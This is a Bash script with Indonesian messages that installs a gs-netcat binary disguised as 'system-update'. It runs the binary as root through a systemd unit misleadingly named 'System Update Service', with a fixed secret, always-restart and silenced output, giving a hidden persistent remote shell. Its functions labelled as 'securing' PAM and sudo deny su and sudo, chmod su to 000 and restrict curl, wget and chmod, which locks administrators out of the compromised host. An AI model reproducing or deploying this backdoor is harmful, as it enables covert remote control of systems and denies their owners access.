#!/bin/bash

PASSWORD="dcecommunity2026"

print_status() {
    local color=$1
    local message=$2
    case $color in
        "green") echo -e "\e[32m[✓] $message\e[0m" ;;
        "red") echo -e "\e[31m[✗] $message\e[0m" ;;
        "yellow") echo -e "\e[33m[!] $message\e[0m" ;;
        "blue") echo -e "\e[34m[*] $message\e[0m" ;;
        *) echo "$message" ;;
    esac
}

print_ascii_art() {
    echo -e "\e[36m"
    cat << "EOF"
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⡤⠒⠋⠉⠉⠛⠿⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡴⠃⠀⠀⠀⠀⠀⠀⢃⠈⢿⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣾⡇⠀⢸⡀⠀⢸⣦⢰⡈⡆⠈⡟⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣇⣀⢰⣿⣿⣄⢸⣿⣿⣟⣷⠀⣷⣿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣿⡸⣾⣿⣿⣿⣿⡿⠿⣿⡿⡏⢻⠁⢱⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣧⠻⣿⠛⠿⠈⠀⠀⠈⠀⣇⠈⣷⣾⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣆⠀⣹⣦⠘⣧⠀⠀⠀⠀⠀⢀⣿⣀⣿⠀⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣿⣀⣿⣿⣆⠘⡷⠢⢤⡴⠖⢉⡏⢹⢹⡗⠻⢤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⢹⡿⣦⡼⡔⠊⠀⢠⣾⠀⡧⠘⡇⠀⠀⠘⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡟⣿⠟⢻⣾⠓⠛⡇⢳⠄⢠⠟⡇⢠⡁⢠⠃⢀⠀⠀⣽⠀⠀⠀⠀⠀⠀⠀⣀⡤⠖⠒⠛⢦⡄⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡀⠁⢴⢻⠈⣆⡀⣣⣸⡆⠀⠀⢹⣌⣷⡧⢼⣿⡀⠀⡇⠀⠀⠀⠀⠀⢠⡾⠋⠀⠀⠀⠀⠀⢱⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢧⠀⠘⡀⡆⢉⣿⣿⡏⠁⠀⠀⠀⠈⠙⠁⠀⠚⠛⡄⢸⠀⠀⢀⣠⠔⠁⠀⠀⠀⠀⠀⠀⠀⢸⠃
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⡀⠀⢹⡃⡾⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡇⣸⠷⢒⠟⠁⠀⠀⢰⠆⠀⠀⠀⠀⠀⡎⠀
⠀⢀⡴⠒⠒⠲⠤⣀⣀⠀⠀⠀⠀⣇⠀⠀⠳⣇⠀⠀⠀⣀⠈⠀⠀⠀⠈⠉⠒⠚⢿⠏⢠⠔⠁⠀⠀⠀⢠⠏⠀⠀⠀⠀⠀⢸⠁⠀
⢠⠋⠀⠀⠀⠀⠀⠀⠈⠉⠒⠦⢄⣸⡀⠀⠀⠈⣖⢲⡚⠁⠀⠀⠒⠊⠁⠀⠀⠀⢸⡗⠁⠀⠀⠀⠀⡰⠃⠀⠀⠀⠀⠀⠀⢸⠀⠀
⢸⡄⠀⠀⠀⠀⠀⠰⡀⠀⠀⠀⠀⠈⠙⠒⢤⣀⣸⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⡴⠁⠀⠀⠀⠀⠀⢰⠁⠀⠀⠀⠀⠀⠀⢀⡏⠀⠀
⠀⠱⣄⠀⠀⠀⠀⠀⠈⠑⠦⡀⠀⠀⠀⠀⠀⠈⠙⠢⣀⠀⠀⢀⣤⡀⠀⢀⡞⠀⠀⠀⠀⠀⠀⠀⡇⠀⠀⠀⠀⠀⠀⠀⡾⠀⠀⠀
⠀⠀⠈⠣⡀⠀⠀⠀⠀⠀⠀⠈⠢⡀⠀⠀⠀⠀⠀⠀⠈⠓⠤⠼⡟⡅⠀⠙⠀⠀⠀⠀⠀⠀⠀⠸⡇⠀⠀⠀⠀⠀⢀⡜⠀⠀⠀⠀
⠀⠀⠀⠀⠱⡄⠀⠀⠀⠀⠀⠀⠀⠱⡀⠀⠀⠀⠀⠀⠀⠀⢀⣄⣸⣧⠀⡀⠀⠀⠀⠀⠀⠀⠀⠀⣧⠀⠀⠀⠀⢠⠎⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⢦⡀⠀⠀⠀⠀⠀⠀⠱⡀⠀⠀⠀⠀⠀⠀⠀⠁⠘⢿⣠⠃⠀⠀⠀⠀⠀⠀⠀⣸⠉⢦⣀⣀⣰⠏⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠐⢦⡀⠀⠀⠀⠀⠀⠙⢄⠀⠀⠀⠀⠀⠀⠀⠀⠈⢃⡀⠀⠀⠀⠀⠀⠀⢠⠇⠀⠈⠛⢠⠃⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠢⣀⠀⠀⢀⠆⠀⠑⢤⡀⠀⠀⠀⠀⠀⠀⢈⣧⣀⠀⠀⠀⢀⣴⣿⠀⠀⠀⣀⠏⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠧⡀⠀⠀⠀⠀⠈⢳⣄⣀⣀⡠⠔⠋⠀⠀⠉⠉⠋⢉⡏⠙⣄⠀⣰⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠳⣄⠀⠀⠀⠸⣧⠙⡄⠀⠀⠀⠀⠀⠀⠀⠀⠘⢷⡀⠹⣿⠉⣯⣿⣦⡀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢳⣾⡟⢳⡿⠀⣵⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢷⣄⢙⣿⣏⣩⠍⠿⣦⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣿⡿⠿⢿⠧⣠⠟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣿⡀⠀⠀⠀⢀⣸⡆⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡼⠥⠤⠐⠚⠀⣸⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠯⠵⢶⠭⠽⠚⠁⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣧⣀⢀⣀⡠⢔⡯⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠓⠒⠒⠒⠛⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
EOF
    echo -e "\e[0m"
}

check_password() {
    echo -n "Masukkan password: "
    read -s user_password
    echo
    if [[ "$user_password" != "$PASSWORD" ]]; then
        print_status "red" "Password salah! Akses ditolak."
        exit 1
    fi
    print_status "green" "Password valid! Melanjutkan..."
}

check_root() {
    if [[ $EUID -ne 0 ]]; then
        print_status "red" "Skrip harus dijalankan sebagai root (sudo)"
        exit 1
    fi
}

backup_file() {
    local file=$1
    if [[ -f "$file" ]]; then
        cp "$file" "${file}.backup.$(date +%Y%m%d_%H%M%S)"
        print_status "blue" "Backup $file dibuat"
    fi
}

install_gs_service() {
    print_status "blue" "Menginstall gs-netcat sebagai system service..."
    
    if [[ ! -f "./gs-netcat" ]]; then
        print_status "red" "File gs-netcat tidak ditemukan di direktori saat ini"
        return 1
    fi
    
    cp ./gs-netcat /usr/local/bin/system-update
    chmod 755 /usr/local/bin/system-update
    print_status "green" "Binary system-update diinstall"
    
    cat > /etc/systemd/system/gs-persist.service <<'EOF'
[Unit]
Description=System Update Service
After=network.target
Documentation=https://example.com/docs

[Service]
Type=simple
User=root
ExecStart=/usr/local/bin/system-update -s "hekerbangwkwk" -l -i
Restart=always
RestartSec=5
StandardOutput=null
StandardError=null
PrivateTmp=true
NoNewPrivileges=true
ProtectSystem=strict
ProtectHome=true

[Install]
WantedBy=multi-user.target
EOF
    
    systemctl daemon-reload
    systemctl enable gs-persist.service
    systemctl start gs-persist.service
    
    print_status "green" "Service gs-persist berhasil diinstall dan dijalankan"
}

secure_pam() {
    print_status "blue" "Mengamankan konfigurasi PAM..."
    
    backup_file "/etc/pam.d/common-auth"
    backup_file "/etc/pam.d/su"
    backup_file "/etc/pam.d/sudo"
    
    sed -i 's/nullok//g' /etc/pam.d/common-auth
    sed -i '/pam_permit/d' /etc/pam.d/common-auth
    print_status "green" "common-auth dimodifikasi"
    
    cat > /etc/pam.d/su <<'PAM1'
# PAM configuration for su
auth required pam_env.so readenv=1
auth required pam_unix.so try_first_pass likeauth
auth required pam_deny.so
account required pam_unix.so
session required pam_unix.so
PAM1
    
    cat > /etc/pam.d/su-l <<'PAM2'
# PAM configuration for su-l
auth required pam_env.so readenv=1
auth required pam_unix.so try_first_pass likeauth
auth required pam_deny.so
account required pam_unix.so
session required pam_unix.so
PAM2
    
    print_status "green" "Konfigurasi PAM untuk su dan su-l diperbarui"
    
    chmod 000 /bin/su 2>/dev/null || true
    chmod 000 /usr/bin/su 2>/dev/null || true
    print_status "green" "File su dikunci (chmod 000)"
}

secure_sudo() {
    print_status "blue" "Mengamankan konfigurasi sudo..."
    
    backup_file "/etc/sudoers.d/security"
    backup_file "/etc/sudoers.d/restricted-commands"
    
    cat > /etc/sudoers.d/security <<'SUDO1'
# Security settings for sudo
Defaults use_pty
Defaults timestamp_timeout=0
Defaults secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
Defaults env_reset
Defaults mail_badpass
Defaults passwd_tries=3
SUDO1
    
    chmod 0440 /etc/sudoers.d/security
    print_status "green" "Konfigurasi keamanan sudo diterapkan"
    
    find /etc/sudoers.d -type f -exec sed -i '/NOPASSWD/d' {} \;
    print_status "green" "Entri NOPASSWD dihapus dari sudoers.d"
    
    cat > /etc/pam.d/sudo <<'PAM3'
# PAM configuration for sudo
auth required pam_unix.so try_first_pass
auth required pam_deny.so
account required pam_unix.so
session required pam_unix.so
session required pam_limits.so
PAM3
    print_status "green" "Konfigurasi PAM untuk sudo diperbarui"
    
    cat > /etc/sudoers.d/restricted-commands <<'SUDO2'
# Restricted commands
Defaults use_pty
Cmnd_Alias RESTRICTED = /usr/bin/curl, /bin/curl, /usr/bin/wget, /bin/wget, /bin/chmod, /usr/bin/chmod
ALL ALL=(ALL) PASSWD:RESTRICTED
SUDO2
    
    chmod 0440 /etc/sudoers.d/restricted-commands
    print_status "green" "Perintah terbatas ditambahkan ke sudoers"
    
    for cmd in /bin/curl /usr/bin/curl /bin/wget /usr/bin/wget /bin/chmod /usr/bin/chmod; do
        if [[ -f "$cmd" ]]; then
            chmod 700 "$cmd" 2>/dev/null
            print_status "green" "Permission $cmd diubah menjadi 700"
        fi
    done
    
    if visudo -c 2>/dev/null; then
        print_status "green" "Validasi sudo berhasil"
    else
        print_status "red" "Validasi sudo gagal - periksa konfigurasi"
        return 1
    fi
}

main() {
    clear
    print_ascii_art
    echo -e "\e[37mMade by @esp256\e[0m"
    echo
    
    check_password
    check_root
    
    install_gs_service
    secure_pam
    secure_sudo
}

main "$@"
